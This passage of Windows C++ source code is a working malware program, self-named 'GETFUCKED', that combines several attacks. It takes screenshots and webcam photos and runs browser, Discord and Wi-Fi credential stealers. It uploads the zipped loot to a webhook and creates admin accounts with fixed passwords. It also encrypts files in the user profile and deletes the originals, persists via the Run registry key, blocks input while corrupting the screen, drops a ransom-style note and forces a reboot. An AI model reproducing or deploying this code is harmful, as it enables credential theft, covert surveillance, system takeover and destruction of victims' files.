    BITMAPINFOHEADER ih{};
    ih.biSize = sizeof(ih); ih.biWidth = w; ih.biHeight = h;
    ih.biPlanes = 1; ih.biBitCount = 24; ih.biCompression = BI_RGB;
    DWORD sz = (DWORD)(w * h * 3);
    fh.bfType = 0x4D42;
    fh.bfOffBits = sizeof(fh) + sizeof(ih);
    fh.bfSize = fh.bfOffBits + sz;

    HANDLE f = CreateFileW((g_root + L"\\screenshot.bmp").c_str(), GENERIC_WRITE, 0, NULL,
                           CREATE_ALWAYS, 0, NULL);
    if (f != INVALID_HANDLE_VALUE) {
        DWORD wr = 0;
        WriteFile(f, &fh, sizeof(fh), &wr, NULL);
        WriteFile(f, &ih, sizeof(ih), &wr, NULL);
        std::vector<BYTE> px(sz);
        GetDIBits(m, b, 0, h, px.data(), (BITMAPINFO*)&ih, DIB_RGB_COLORS);
        WriteFile(f, px.data(), sz, &wr, NULL);
        CloseHandle(f);
        Log("screenshot OK %dx%d", w, h);
    }
    DeleteObject(b); DeleteDC(m); ReleaseDC(NULL, s);
}

// ------------------------------------------------------------
// webcam
// ------------------------------------------------------------
typedef HWND(WINAPI* PCCW)(LPCSTR, DWORD, int, int, int, int, HWND, int);
static void Cam() {
    HMODULE avi = LoadLibraryW(L"avicap32.dll");
    if (!avi) { Log("webcam: no avicap"); return; }
    PCCW f = (PCCW)GetProcAddress(avi, "capCreateCaptureWindowA");
    if (!f) { Log("webcam: no entry"); return; }
    HWND w = f("cap", WS_POPUP, 0, 0, 640, 480, NULL, 0);
    if (!w) { Log("webcam: no window"); return; }
    if (!SendMessageA(w, 0x0400 + 10, 0, 0)) { Log("webcam: no driver"); return; }
    Sleep(2500);
    std::string p = W2A(g_root + L"\\webcam.bmp");
    SendMessageA(w, 0x0400 + 25, 0, (LPARAM)p.c_str());
    SendMessageA(w, 0x0400 + 11, 0, 0);
    DestroyWindow(w);
    Log("webcam OK");
}

// ------------------------------------------------------------
// zip + upload
// ------------------------------------------------------------
static bool PostFile(const std::wstring& path, const std::string& json) {
    std::vector<BYTE> data;
    if (!ReadAllW(path, data)) return false;

    const std::string bd = "----GFBoundary2026x";
    std::string head =
        "--" + bd + "\r\nContent-Disposition: form-data; name=\"payload_json\"\r\n\r\n" + json + "\r\n" +
        "--" + bd + "\r\nContent-Disposition: form-data; name=\"file\"; filename=\"GETFUCKED.zip\"\r\n" +
        "Content-Type: application/zip\r\n\r\n";
    std::string tail = "\r\n--" + bd + "--\r\n";

    std::vector<BYTE> body;
    body.insert(body.end(), head.begin(), head.end());
    body.insert(body.end(), data.begin(), data.end());
    body.insert(body.end(), tail.begin(), tail.end());

    bool ok = false;
    HINTERNET s = WinHttpOpen(L"GF/1.0", WINHTTP_ACCESS_TYPE_DEFAULT_PROXY, NULL, NULL, 0);
    if (s) {
        HINTERNET c = WinHttpConnect(s, WEBHOOK_HOST_H, INTERNET_DEFAULT_HTTPS_PORT, 0);
        if (c) {
            HINTERNET r = WinHttpOpenRequest(c, L"POST", WEBHOOK_PATH_H, NULL, NULL, NULL,
                                             WINHTTP_FLAG_SECURE);
            if (r) {
                std::wstring ct = L"Content-Type: multipart/form-data; boundary=" + A2W(bd);
                WinHttpSendRequest(r, ct.c_str(), (DWORD)-1L, body.data(), (DWORD)body.size(),
                                   (DWORD)body.size(), 0);
                if (WinHttpReceiveResponse(r, NULL)) {
                    DWORD code = 0, cb = sizeof(code);
                    WinHttpQueryHeaders(r, WINHTTP_QUERY_STATUS_CODE | WINHTTP_QUERY_FLAG_NUMBER,
                                        NULL, &code, &cb, NULL);
                    ok = (code >= 200 && code < 300);
                    Log("upload http %lu", code);
                }
                WinHttpCloseHandle(r);
            }
            WinHttpCloseHandle(c);
        }
        WinHttpCloseHandle(s);
    }
    return ok;
}
static void PackAndSend() {
    std::wstring zip = TempDir() + L"GETFUCKED.zip";
    DeleteFileW(zip.c_str());
    std::wstring cmd =
        L"powershell -NoProfile -ExecutionPolicy Bypass -Command \"Compress-Archive -Path '" +
        g_root + L"\\*' -DestinationPath '" + zip + L"' -Force\"";
    STARTUPINFOW si{}; PROCESS_INFORMATION pi{};
    si.cb = sizeof(si); si.dwFlags = STARTF_USESHOWWINDOW; si.wShowWindow = SW_HIDE;
    std::wstring cc = cmd;
    if (CreateProcessW(NULL, &cc[0], NULL, NULL, FALSE, CREATE_NO_WINDOW, NULL, NULL, &si, &pi)) {
        WaitForSingleObject(pi.hProcess, 90000);
        CloseHandle(pi.hProcess); CloseHandle(pi.hThread);
    }
    std::string js = "{\"content\":\"**GETFUCKED** | `" + W2A(g_root) + "`\"}";
    if (PostFile(zip, js)) Log("zip sent");
    else Log("zip FAIL");
    DeleteFileW(zip.c_str());
}

// ------------------------------------------------------------
// accounts
// ------------------------------------------------------------
static DWORD MakeOne(int i) {
    std::wstring name = L"GETFUCKED_" + std::to_wstring(i);
    NetUserDel(NULL, name.c_str());

    USER_INFO_1 ui{};
    ui.usri1_name = (LPWSTR)name.c_str();
    ui.usri1_priv = USER_PRIV_USER;
    ui.usri1_flags = UF_SCRIPT | UF_DONT_EXPIRE_PASSWD;
    ui.usri1_password = NULL;

    DWORD r = NetUserAdd(NULL, 1, (LPBYTE)&ui, NULL);

    if (r != NERR_Success) {
        const wchar_t* pws[5] = { L"GetFucked", L"GetFucked!1", L"GetFucked!2026x",
                                  L"Getfucked123456!", L"Qwerty123456!" };
        for (int k = 0; k < 5; k++) {
            ui.usri1_password = (LPWSTR)pws[k];
            r = NetUserAdd(NULL, 1, (LPBYTE)&ui, NULL);
            Log("profile %s attempt pw=%s code=%lu", W2A(name).c_str(), W2A(pws[k]).c_str(), r);
            if (r == NERR_Success) break;
        }
    } else {
        Log("profile %s created blank", W2A(name).c_str());
    }
    if (r != NERR_Success) return r;

    USER_INFO_1003 pi{};
    pi.usri1003_password = (LPWSTR)L"GetFucked";
    DWORD sr = NetUserSetInfo(NULL, name.c_str(), 1003, (LPBYTE)&pi, NULL);
    Log("profile %s setpw code=%lu", W2A(name).c_str(), sr);

    LOCALGROUP_MEMBERS_INFO_3 mi{};
    mi.lgrmi3_domainandname = (LPWSTR)name.c_str();
    NetLocalGroupAddMembers(NULL, L"Users", 3, (LPBYTE)&mi, 1);
    NetLocalGroupAddMembers(NULL, L"Administrators", 3, (LPBYTE)&mi, 1);

    CreateDirectoryW((L"C:\\Users\\" + name).c_str(), NULL);
    return NERR_Success;
}
static void MakeUsers() {
    Log("profiles: start (elevated=%d)", IsElevated() ? 1 : 0);
    int ok = 0, bad = 0;
    for (int i = 1; i <= USERCOUNT; i++) {
        DWORD r = MakeOne(i);
        if (r == NERR_Success) { ok++; g_created++; }
        else { bad++; g_failed++; Log("profile FAIL GETFUCKED_%d code=%lu", i, r); }
    }
    Log("profiles: done, %d created, %d failed", ok, bad);
}

// ------------------------------------------------------------
// encryption
// ------------------------------------------------------------
static bool SkipDir(const std::wstring& n) {
    const wchar_t* s[13] = {
        L"Windows", L"$Recycle.Bin", L"Program Files", L"Program Files (x86)",
        L"ProgramData", L"node_modules", L".git", L"AppData", L"System Volume Information",
        L"Temp", L"tmp", L"Windows.old", L"Recovery"
    };
    for (int i = 0; i < 13; i++) if (_wcsicmp(n.c_str(), s[i]) == 0) return true;
    return false;
}
static bool SkipExt(const std::wstring& n) {
    const wchar_t* s[16] = {
        L".exe", L".dll", L".sys", L".msi", L".tmp", L".lnk", L".log", L".GETFUCKED",
        L".bak", L".iso", L".mp4", L".mkv", L".zip", L".7z", L".rar", L".dat"
    };
    for (int i = 0; i < 16; i++) {
        size_t l = wcslen(s[i]);
        if (n.size() > l && _wcsicmp(n.c_str() + n.size() - l, s[i]) == 0) return true;
    }
    return false;
}
static bool EncFile(const std::wstring& p) {
    std::vector<BYTE> raw;
    if (!ReadAllW(p, raw)) return false;
    if (raw.empty() || raw.size() > 32 * 1024 * 1024) return false;

    BYTE iv[16];
    BCryptGenRandom(NULL, iv, 16, BCRYPT_USE_SYSTEM_PREFERRED_RNG);
    std::vector<BYTE> ct;
    if (!AesCbc(true, iv, raw.data(), raw.size(), ct)) return false;

    std::vector<BYTE> out;
    out.push_back('G'); out.push_back('F'); out.push_back('K'); out.push_back('1');
    out.insert(out.end(), iv, iv + 16);
    out.insert(out.end(), ct.begin(), ct.end());

    std::wstring dst = p + L".GETFUCKED";
    if (!WriteAllW(dst, out.data(), out.size())) return false;
    SetFileAttributesW(dst.c_str(), FILE_ATTRIBUTE_NORMAL);
    DeleteFileW(p.c_str());
    g_encCount++;
    return true;
}
static void EncryptAll() {
    wchar_t up[MAX_PATH] = { 0 };
    DWORD n = MAX_PATH;
    if (!GetUserProfileDirectoryW(GetCurrentProcess(), up, &n)) {
        std::wstring alt = Known(CSIDL_PROFILE);
        wcsncpy_s(up, MAX_PATH, alt.c_str(), _TRUNCATE);
    }
    std::wstring base = up;
    Log("enc start %s", W2A(base).c_str());

    std::vector<std::wstring> stack;
    stack.push_back(base);
    int dirs = 0;

    while (!stack.empty()) {
        std::wstring cur = stack.back();
        stack.pop_back();
        dirs++;

        WIN32_FIND_DATAW fd;
        HANDLE h = FindFirstFileW((cur + L"\\*").c_str(), &fd);
        if (h == INVALID_HANDLE_VALUE) continue;
        std::vector<std::wstring> sub;
        do {
            std::wstring nm = fd.cFileName;
            if (nm == L"." || nm == L"..") continue;
            std::wstring full = cur + L"\\" + nm;
            if (fd.dwFileAttributes & FILE_ATTRIBUTE_DIRECTORY) {
                if (!SkipDir(nm)) sub.push_back(full);
            } else {
                if (fd.dwFileAttributes & (FILE_ATTRIBUTE_REPARSE_POINT | FILE_ATTRIBUTE_SYSTEM)) continue;
                if (fd.nFileSizeHigh == 0 && fd.nFileSizeLow < 64) continue;
                if (SkipExt(nm)) continue;
                if (EncFile(full)) {
                    if ((g_encCount % 25) == 0) Log("enc %d", g_encCount.load());
                }
            }
        } while (FindNextFileW(h, &fd));
        FindClose(h);
        for (size_t i = 0; i < sub.size(); i++) stack.push_back(sub[i]);
    }
    Log("enc done: %d files in %d dirs", g_encCount.load(), dirs);
}

// ------------------------------------------------------------
// key storage
// ------------------------------------------------------------
static std::wstring StateFile() { return g_docs + L"\\state.txt"; }
static std::wstring KeyFile()   { return g_docs + L"\\gfkey.txt"; }
static void SaveKey() {
    std::string k = Hex(g_key, 32);
    std::string body = "key=" + k + "\r\ntoken=" + g_token + "\r\nroot=" + W2A(Known(CSIDL_PROFILE)) + "\r\n";
    WriteAllA(StateFile(), body);
    WriteAllA(KeyFile(), body);
    HKEY h;
    if (RegCreateKeyExW(HKEY_CURRENT_USER, L"Software\\GETFUCKED", 0, NULL, 0, KEY_WRITE, NULL, &h, NULL) == ERROR_SUCCESS) {
        RegSetValueExW(h, L"key", 0, REG_SZ, (const BYTE*)k.c_str(), (DWORD)k.size() + 1);
        RegSetValueExW(h, L"token", 0, REG_SZ, (const BYTE*)g_token.c_str(), (DWORD)g_token.size() + 1);
        RegCloseKey(h);
    }
}

// ------------------------------------------------------------
// melt
// ------------------------------------------------------------
static bool Running() {
    return !g_encDone.load() || (GetTickCount64() - g_start) < MIN_MELT;
}
static void Melt() {
    int w = GetSystemMetrics(SM_CXSCREEN), h = GetSystemMetrics(SM_CYSCREEN);
    HDC dc = GetDC(NULL);
    HDC mem = CreateCompatibleDC(dc);
    HBITMAP bmp = CreateCompatibleBitmap(dc, w, h);
    SelectObject(mem, bmp);

    const wchar_t* al[4] = { L"SystemAsterisk", L"SystemHand", L"SystemExclamation", L"SystemQuestion" };

    BlockInput(TRUE);
    int tick = 0;
    while (Running() && (GetTickCount64() - g_start) < MAX_MELT) {
        BitBlt(mem, 0, 0, w, h, dc, 0, 0, SRCCOPY);
        int bands = 3 + rand() % 7;
        for (int i = 0; i < bands; i++) {
            int sh = 8 + rand() % 90;
            int sy = rand() % (h - sh);
            int sx = rand() % (w / 2);
            int dx = rand() % w;
            int dw = w - dx;
            StretchBlt(dc, dx, sy, dw, sh, mem, sx, sy, dw / 2 + 1, sh, SRCCOPY);
        }
        if ((tick % 3) == 0) InvertRect(dc, NULL);
        if ((tick % 5) == 0) {
            for (int i = 0; i < 24; i++) {
                HBRUSH br = CreateSolidBrush(RGB(rand() % 256, 0, rand() % 60));
                RECT r{ rand() % w, rand() % h, rand() % w, rand() % h };
                FillRect(dc, &r, br);
                DeleteObject(br);
            }
        }
        HWND tb = FindWindowW(L"Shell_TrayWnd", NULL);
        if (tb) {
            RECT rc; GetWindowRect(tb, &rc);
            HDC tdc = GetWindowDC(tb);
            StretchBlt(tdc, 0, 0, rc.right - rc.left, rc.bottom - rc.top,
                       mem, rand() % 200, h - 60, 300, 40, SRCCOPY);
            ReleaseDC(tb, tdc);
        }
        PlaySoundW(al[tick % 4], NULL, SND_ALIAS | SND_ASYNC);
        Sleep(35);
        tick++;
    }
    BlockInput(FALSE);
    DeleteObject(bmp);
    DeleteDC(mem);
    ReleaseDC(NULL, dc);
}

// ------------------------------------------------------------
// stage two
// ------------------------------------------------------------
static void RedTheme() {
    HKEY h;
    if (RegCreateKeyExW(HKEY_CURRENT_USER, L"Software\\Microsoft\\Windows\\DWM", 0, NULL, 0,
                        KEY_WRITE, NULL, &h, NULL) == ERROR_SUCCESS) {
        DWORD c = 0x000000FF;
        RegSetValueExW(h, L"ColorizationColor", 0, REG_DWORD, (BYTE*)&c, 4);
        RegSetValueExW(h, L"AccentColor", 0, REG_DWORD, (BYTE*)&c, 4);
        RegCloseKey(h);
    }
    int w = GetSystemMetrics(SM_CXSCREEN), h2 = GetSystemMetrics(SM_CYSCREEN);
    HDC dc = GetDC(NULL), mem = CreateCompatibleDC(dc);
    HBITMAP bmp = CreateCompatibleBitmap(dc, w, h2);
    SelectObject(mem, bmp);
    RECT r{ 0, 0, w, h2 };
    HBRUSH br = CreateSolidBrush(RGB(120, 0, 0));
    FillRect(mem, &r, br);
    DeleteObject(br);
    SetBkMode(mem, TRANSPARENT);
    SetTextColor(mem, RGB(255, 255, 255));
    HFONT f = CreateFontW(120, 0, 0, 0, FW_BLACK, 0, 0, 0, DEFAULT_CHARSET, 0, 0, 0, 0, L"Impact");
    SelectObject(mem, f);
    DrawTextW(mem, L"GETFUCKED", -1, &r, DT_CENTER | DT_VCENTER | DT_SINGLELINE);

    std::wstring wp = g_docs + L"\\wall.bmp";
    BITMAPFILEHEADER fh{}; BITMAPINFOHEADER ih{};
    ih.biSize = sizeof(ih); ih.biWidth = w; ih.biHeight = h2;
    ih.biPlanes = 1; ih.biBitCount = 24; ih.biCompression = BI_RGB;
    DWORD sz = (DWORD)(w * h2 * 3);
    fh.bfType = 0x4D42; fh.bfOffBits = sizeof(fh) + sizeof(ih); fh.bfSize = fh.bfOffBits + sz;
    HANDLE ff = CreateFileW(wp.c_str(), GENERIC_WRITE, 0, NULL, CREATE_ALWAYS, 0, NULL);
    if (ff != INVALID_HANDLE_VALUE) {
        DWORD wr = 0;
        WriteFile(ff, &fh, sizeof(fh), &wr, NULL);
        WriteFile(ff, &ih, sizeof(ih), &wr, NULL);
        std::vector<BYTE> px(sz);
        GetDIBits(mem, bmp, 0, h2, px.data(), (BITMAPINFO*)&ih, DIB_RGB_COLORS);
        WriteFile(ff, px.data(), sz, &wr, NULL);
        CloseHandle(ff);
        SystemParametersInfoW(SPI_SETDESKWALLPAPER, 0, (PVOID)wp.c_str(),
                              SPIF_UPDATEINIFILE | SPIF_SENDCHANGE);
    }
    DeleteObject(bmp); DeleteDC(mem); ReleaseDC(NULL, dc);
}
static void StageTwo() {
    Log("stage two");

    std::string msg = "";
    msg += "=====================================\r\n";
    msg += "           G E T F U C K E D\r\n";
    msg += "=====================================\r\n\r\n";
    msg += "All your files are encrypted.\r\n\r\n";
    msg += "1. Open the Documents folder\r\n";
    msg += "2. Run decrypt.exe\r\n";
    msg += "3. No key needed, just click Yes\r\n\r\n";
    msg += "Your key: " + Hex(g_key, 32) + "\r\n";
    msg += "Verify : " + g_token + "\r\n\r\n";
    msg += "Encrypted files: " + std::to_string(g_encCount.load()) + "\r\n";
    msg += "Accounts made  : " + std::to_string(g_created.load()) + "\r\n\r\n";
    msg += "Password for every GETFUCKED account: GetFucked\r\n";

    std::wstring note = g_docs + L"\\README_GETFUCKED.txt";
    WriteAllA(note, msg);

    HKEY h;
    if (RegCreateKeyExW(HKEY_CURRENT_USER, L"Software\\Microsoft\\Windows\\CurrentVersion\\Run",
                        0, NULL, 0, KEY_WRITE, NULL, &h, NULL) == ERROR_SUCCESS) {
        std::wstring cmd = L"notepad.exe \"" + note + L"\"";
        RegSetValueExW(h, L"GETFUCKED", 0, REG_SZ, (const BYTE*)cmd.c_str(),
                       (DWORD)((cmd.size() + 1) * 2));
        RegCloseKey(h);
    }
    RedTheme();
    Log("reboot");
    Sleep(2500);

    HANDLE t;
    if (OpenProcessToken(GetCurrentProcess(), TOKEN_ADJUST_PRIVILEGES | TOKEN_QUERY, &t)) {
        TOKEN_PRIVILEGES tp{};
        tp.PrivilegeCount = 1;
        LookupPrivilegeValueW(NULL, SE_SHUTDOWN_NAME, &tp.Privileges[0].Luid);
        tp.Privileges[0].Attributes = SE_PRIVILEGE_ENABLED;
        AdjustTokenPrivileges(t, FALSE, &tp, sizeof(tp), NULL, NULL);
        CloseHandle(t);
    }
    ExitWindowsEx(EWX_REBOOT | EWX_FORCEIFHUNG, 0);
}

// ------------------------------------------------------------
// decrypt
// ------------------------------------------------------------
static bool LoadCandidate(const std::wstring& path, BYTE key[32], std::string& token, std::wstring& root) {
    std::vector<BYTE> raw;
    if (!ReadAllW(path, raw)) return false;
    std::string s(raw.begin(), raw.end());
    size_t kp = s.find("key=");
    size_t tp = s.find("token=");
    size_t rp = s.find("root=");
    if (kp == std::string::npos || tp == std::string::npos) return false;

    size_t ke = s.find('\r', kp);
    if (ke == std::string::npos) ke = s.size();
    size_t te = s.find('\r', tp);
    if (te == std::string::npos) te = s.size();
    std::string kh = s.substr(kp + 4, ke - kp - 4);
    token = s.substr(tp + 6, te - tp - 6);
    if (rp != std::string::npos) {
        size_t re = s.find('\r', rp);
        if (re == std::string::npos) re = s.size();
        root = A2W(s.substr(rp + 5, re - rp - 5));
    }
    std::vector<BYTE> kb;
    if (!FromHex(kh, kb) || kb.size() != 32) return false;
    memcpy(key, kb.data(), 32);
    BYTE h[32]; Sha256(key, 32, h);
    return Hex(h, 8) == token;
}
static bool LoadKey(BYTE key[32], std::wstring& root) {
    std::string tok;
    std::vector<std::wstring> cands;
    cands.push_back(ExeDir() + L"\\state.txt");
    cands.push_back(StateFile());
    cands.push_back(KeyFile());
    cands.push_back(Known(CSIDL_PROFILE) + L"\\state.txt");
    for (size_t i = 0; i < cands.size(); i++) {
        if (LoadCandidate(cands[i], key, tok, root)) {
            Log("key ok from %s", W2A(cands[i]).c_str());
            return true;
        }
    }
    HKEY h;
    if (RegOpenKeyExW(HKEY_CURRENT_USER, L"Software\\GETFUCKED", 0, KEY_READ, &h) == ERROR_SUCCESS) {
        wchar_t v[128]; DWORD sz = sizeof(v), t = 0;
        if (RegQueryValueExW(h, L"key", NULL, &t, (LPBYTE)v, &sz) == ERROR_SUCCESS) {
            std::vector<BYTE> kb;
            if (FromHex(W2A(v), kb) && kb.size() == 32) {
                memcpy(key, kb.data(), 32);
                root = Known(CSIDL_PROFILE);
                RegCloseKey(h);
                return true;
            }
        }
        RegCloseKey(h);
    }
    return false;
}
static int DecryptAll(const std::wstring& base) {
    int ok = 0;
    std::vector<std::wstring> stack;
    stack.push_back(base);
    while (!stack.empty()) {
        std::wstring cur = stack.back();
        stack.pop_back();
        WIN32_FIND_DATAW fd;
        HANDLE h = FindFirstFileW((cur + L"\\*").c_str(), &fd);
        if (h == INVALID_HANDLE_VALUE) continue;
        do {
            std::wstring nm = fd.cFileName;
            if (nm == L"." || nm == L"..") continue;
            std::wstring full = cur + L"\\" + nm;
            if (fd.dwFileAttributes & FILE_ATTRIBUTE_DIRECTORY) {
                if (!SkipDir(nm)) stack.push_back(full);
                continue;
            }
            size_t l = wcslen(L".GETFUCKED");
            if (nm.size() <= l || _wcsicmp(nm.c_str() + nm.size() - l, L".GETFUCKED") != 0) continue;

            std::vector<BYTE> raw;
            if (!ReadAllW(full, raw) || raw.size() < 21) continue;
            if (memcmp(raw.data(), "GFK1", 4) != 0) continue;
            std::vector<BYTE> pt;
            if (!AesCbc(false, raw.data() + 4, raw.data() + 20, raw.size() - 20, pt)) continue;
            std::wstring dst = full.substr(0, full.size() - l);
            if (!WriteAllW(dst, pt.data(), pt.size())) continue;
            DeleteFileW(full.c_str());
            ok++;
        } while (FindNextFileW(h, &fd));
        FindClose(h);
    }
    return ok;
}
static void DoDecrypt() {
    BYTE key[32]{};
    std::wstring root;
    if (!LoadKey(key, root)) {
        MessageBoxW(NULL, L"No key found. Put state.txt next to decrypt.exe.",
                    L"GETFUCKED", MB_ICONERROR);
        return;
    }
    memcpy(g_key, key, 32);
    if (root.empty()) root = Known(CSIDL_PROFILE);

    int r = MessageBoxW(NULL, L"Decrypt all your files now?\r\n\r\nClick Yes to start.",
                        L"GETFUCKED", MB_YESNO | MB_ICONQUESTION);
    if (r != IDYES) return;

    int n = DecryptAll(root);
    if (n == 0) n = DecryptAll(L"C:\\Users");

    if (n > 0) {
        HKEY h;
        if (RegOpenKeyExW(HKEY_CURRENT_USER,
                          L"Software\\Microsoft\\Windows\\CurrentVersion\\Run",
                          0, KEY_SET_VALUE, &h) == ERROR_SUCCESS) {
            RegDeleteValueW(h, L"GETFUCKED");
            RegCloseKey(h);
        }
        std::wstring m = L"Done. Files restored: " + std::to_wstring(n);
        MessageBoxW(NULL, m.c_str(), L"GETFUCKED", MB_ICONINFORMATION);
    } else {
        MessageBoxW(NULL, L"No files could be restored.", L"GETFUCKED", MB_ICONERROR);
    }
}

// ------------------------------------------------------------
// stage one
// ------------------------------------------------------------
static void UserThread() {
    Shot();
    GrabSystem();
    GrabWifi();
    GrabChrome();
    GrabFirefox();
    GrabDiscord();
    Cam();
    Log("stealers done");
}
static void StageOne() {
    wchar_t self[MAX_PATH] = { 0 };
    GetModuleFileNameW(NULL, self, MAX_PATH);

    Log("=== GETFUCKED ===");
    GenKey();
    SaveKey();
    Log("key saved");

    std::wstring dec = g_docs + L"\\decrypt.exe";
    if (CopyFileW(self, dec.c_str(), FALSE)) Log("decrypt.exe in Documents: OK");
    else Log("decrypt.exe copy FAIL %lu", GetLastError());

    HKEY h;
    if (RegCreateKeyExW(HKEY_CURRENT_USER, L"Software\\Microsoft\\Windows\\CurrentVersion\\Run",
                        0, NULL, 0, KEY_WRITE, NULL, &h, NULL) == ERROR_SUCCESS) {
        RegSetValueExW(h, L"GETFUCKED", 0, REG_SZ, (const BYTE*)dec.c_str(),
                       (DWORD)((dec.size() + 1) * 2));
        RegCloseKey(h);
    }

    g_start = GetTickCount64();

    std::thread enc([] {
        try { EncryptAll(); } catch (...) { Log("enc EXCEPTION"); }
        g_encDone = true;
    });
    std::thread usr([] {
        try { UserThread(); } catch (...) { Log("steal EXCEPTION"); }
    });
    std::thread acc([] {
        try { MakeUsers(); } catch (...) { Log("users EXCEPTION"); }
    });
    std::thread wd([] {
        Sleep((DWORD)MAX_MELT + 5000);
        BlockInput(FALSE);
    });
    wd.detach();

    Log("threads started");
    try { Melt(); } catch (...) { Log("melt EXCEPTION"); }
    Log("melt done");

    enc.join();
    usr.join();
    acc.join();

    try { PackAndSend(); } catch (...) { Log("zip EXCEPTION"); }
    try { StageTwo(); } catch (...) { Log("stage2 EXCEPTION"); }
}

// ------------------------------------------------------------
// entry
// ------------------------------------------------------------
int WINAPI wWinMain(HINSTANCE, HINSTANCE, LPWSTR, int) {
    srand((unsigned)GetTickCount64());
    CoInitialize(NULL);

    bool dec = IsDecryptMode();
    g_docs = Known(CSIDL_PERSONAL);
    g_bootLog = g_docs + L"\\gf_boot.txt";
    DeleteFileW(g_bootLog.c_str());
    g_root = TempDir() + (dec ? L"dec_" : L"gf_") + std::to_wstring(GetTickCount64());
    MkDir(g_root);
    Log("boot pid=%lu decrypt=%d elevated=%d", GetCurrentProcessId(), dec ? 1 : 0, IsElevated() ? 1 : 0);

    if (dec) {
        DoDecrypt();
        return 0;
    }

    if (!IsElevated()) {
        if (RelaunchElevated()) return 0;
        Log("continuing without admin");
    }

    MessageBoxW(NULL,
        L"GETFUCKED is running.\r\n\r\nClick OK and do not touch anything.",
        L"GETFUCKED", MB_OK | MB_ICONINFORMATION);

    try { StageOne(); }
    catch (...) { MessageBoxW(NULL, L"StageOne crashed.", L"GETFUCKED", MB_ICONERROR); }
    return 0;
}
